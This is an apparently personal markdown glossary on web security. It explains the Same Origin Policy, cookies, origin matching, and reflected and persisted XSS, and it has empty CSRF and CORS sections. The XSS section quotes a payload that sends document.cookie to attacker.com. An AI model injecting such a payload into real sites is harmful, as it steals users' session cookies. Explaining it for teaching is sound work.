# Web Security

## Glossary

### Same Origin Policy
If a user is logged into their banking site in one browser tab, without the *Same Origin Policy*, a malicious site opened in another tab or window could perform actions in the banking application on behalf of the user.

This would allow the malicious site to view banking account information or transfer funds by including a script within the malicious site's page that makes requests to the banking site's servers.

#### Cookies
This policy also restricts cookie access to browser tabs and windows to pages with the same origin.  Therefore, a malicious site cannot read or use cookies from your banking web app open in another tab.

This is important because cookies are usually how web applications authenticate requests.  Without cookies, a user would need to provide their credentials with each request.

#### Origin
Two *origins* are considered the same if they match all of the following:

* protocol
* host
* port

For example, these contain the same origin:
* `http://example.com`
* `http://example.com/`
* `http://example.com/some_path`

Whereas these do not:
| URL | Difference from `http://example.com` |
| --- | --- |
| `https://example.com`  | protocol |
| `http://www.example.com` | host |
| `http://example.org` | domain |
| `http://example.com:8080 | port |

#### References
* [Same Origin Security Policy - Javascript.info](http://javascript.info/tutorial/same-origin-security-policy)
* [Same Origin Policy - Wikipedia](https://en.wikipedia.org/wiki/Same-origin_policy)
* [Why is same origin policy important - StackExchange](http://security.stackexchange.com/questions/8264/why-is-the-same-origin-policy-so-important)

### Cross Site Scripting (XSS)
If a server does not properly sanitize inputs, a malicious entity can inject JavaScript code that will run when the server renders the input on the page.

It's common for pages to display the search terms entered when displaying results.  If the user entered inputs are not sanitized, the following could occur:
1. an attacker enters `<script>window.open("http://attacker.com?cookie=" + document.cookie)</script>` and clicks *search*.
1. the script is embedded into the page.
1. the browser executes the script once the request is submitted and the page attempts to display the entered text.
1. this script will send the cookie for the user to the attacker, which allows the attacker to make requests to the application on behalf of the user.

#### Reflected (Non-Persistent)
The above scenario is an example of a `Reflected` or non-persistent XSS vulnerability.

The malicious script can also be attached as query params to a URL and included in an email.  A user can unknowingly click on an email link and the server may unwittingly run the script if sanitization doesn't occur.

#### Persisted
Persistent vulnerabilities can occur when user input isn't sanitized before being persisted, usually in the server's database.

Whenever these inputs are rendered to users, the browser will execute any injected commands.

*Persisted* XSS is less common, but can be much worse, as it does not require luring users to click on a link.

#### References
* [Why is same origin policy important - StackExchange](http://security.stackexchange.com/questions/8264/why-is-the-same-origin-policy-so-important)
* [Cross-Site Scripting - Wikipedia](https://en.wikipedia.org/wiki/Cross-site_scripting)

### Cross Site Request Forgery (CSRF)

### Cross Origin Request Sharing (CORS)



#### References
* [Understading Rails' protect_from_forgery - nVisium](https://nvisium.com/blog/2014/09/10/understanding-protectfromforgery/)
* [AJAX, CSRF, and CORS - Django Rest Framework](http://www.django-rest-framework.org/topics/ajax-csrf-cors/)
